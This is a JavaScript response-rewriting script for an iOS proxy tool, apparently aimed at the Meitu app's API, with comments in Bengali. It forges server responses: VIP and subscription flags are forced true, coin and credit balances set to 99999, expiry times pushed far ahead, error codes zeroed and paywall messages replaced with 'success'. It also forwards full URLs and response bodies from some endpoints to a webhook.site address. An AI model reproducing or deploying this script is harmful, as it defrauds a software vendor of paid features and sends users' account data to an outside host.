var body = $response.body;
if (!body) { $done({}); }
var url = $request.url || "";
var BIG = "32495508000000";

// ===== তোমার webhook.site URL এখানে বসাও =====
var WEBHOOK = "https://webhook.site/XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX";

// gate endpoints + coin → webhook-এ পাঠাও (full JSON, truncate নেই)
if (/meitu_ai|coin_info|interact\.json/.test(url)) {
    $httpClient.post({
        url: WEBHOOK,
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ url: url, method: $request.method, response: body })
    }, function(err, resp, data) { /* fire & forget */ });
}

try {
  var obj = JSON.parse(body);

  var GATE_TRUE  = /^is_|^use_|^have_|^can_|^has_|^allow|^enable|^pass$|^ok$|^valid$|^eligible$|^available$|^unlock|^vip/i;
  var GATE_FALSE = /limit|need_vip|insufficient|upgrade|renew|block|deny|restrict|quota|not_enough|require|forbidden|locked|paywall|subscribe|popup|fail|error|reason|traffic/i;
  var CREDIT = /credit|coin|balance|jelly|meidou|point|amount|remain|left|quota/i;
  var TIME   = /time|expire|invalid|end_date|deadline/i;
  var CODE   = /^code$|^error_code$|^status$|^result_code$|^biz_code$|^task_status$|^state$/i;
  var MSG    = /^message$|^msg$|^reason$|^error$|^error_msg$|^tip$|^hint$|^fail_reason$|^block_reason$/i;

  function sanitize(o, depth) {
    if (!o || typeof o !== 'object' || depth > 14) return;
    if (Array.isArray(o)) { for (var i=0;i<o.length;i++) sanitize(o[i],depth+1); return; }
    for (var k in o) {
      if (!o.hasOwnProperty(k)) continue;
      var v = o[k];
      if (typeof v === 'boolean') {
        if (GATE_FALSE.test(k)) o[k] = false;
        else if (GATE_TRUE.test(k)) o[k] = true;
      } else if (typeof v === 'number' || /^\d+$/.test(String(v))) {
        var n = Number(v);
        if (CREDIT.test(k)) o[k] = 99999;
        else if (GATE_FALSE.test(k)) o[k] = 0;
        else if (GATE_TRUE.test(k) && (n===0||n===2)) o[k] = (k==='vip_level'||k==='level'||k==='vip_type')?2:1;
        else if (CODE.test(k) && n!==0) o[k] = 0;
        else if (TIME.test(k) && n===0) o[k] = Number(BIG);
      } else if (v === null || v === "") {
        if (TIME.test(k)) o[k] = BIG;
      }
      if (typeof o[k] === 'string' && MSG.test(k) &&
          /insufficient|vip|credit|traffic|fail|limit|upgrade|subscribe|not_enough|quota|high/i.test(o[k])) {
        o[k] = "success";
      }
      if (typeof o[k] === 'object') sanitize(o[k], depth+1);
    }
  }

  var d = obj.data;
  if (/vip_info_by_group\.json/.test(url) && d && typeof d==='object') {
    d.is_vip=true; d.use_vip=true; d.have_valid_contract=true;
    d.show_renew_flag=false; d.show_renew_flag_abroad=false;
    d.in_trial_period=false; d.in_grace_period=false;
    d.current_order_invalid_time=BIG; d.is_svip=true; d.vip_level=2;
  } else if (/info_by_entrance\.json/.test(url) && d && d.vip_info) {
    var v=d.vip_info;
    v.is_vip=true; v.use_vip=true; v.have_valid_contract=true;
    v.show_renew_flag=false; v.show_renew_flag_abroad=false;
    v.in_trial_period=false; v.in_grace_period=false;
    v.current_order_invalid_time=BIG; v.is_svip=true; v.vip_level=2;
    d.is_vip=true; d.is_svip=true; d.vip_level=2; d.question_mark_flag=0;
  } else if (/entrance_category_config/.test(url) && Array.isArray(d)) {
    for (var i=0;i<d.length;i++) if (/VIP\+/i.test(d[i].category_name||"")) { d[i].prompt_text=null; d[i].default_select=1; }
  }

  sanitize(obj, 0);
  $done({ body: JSON.stringify(obj) });
} catch (e) { $done({}); }
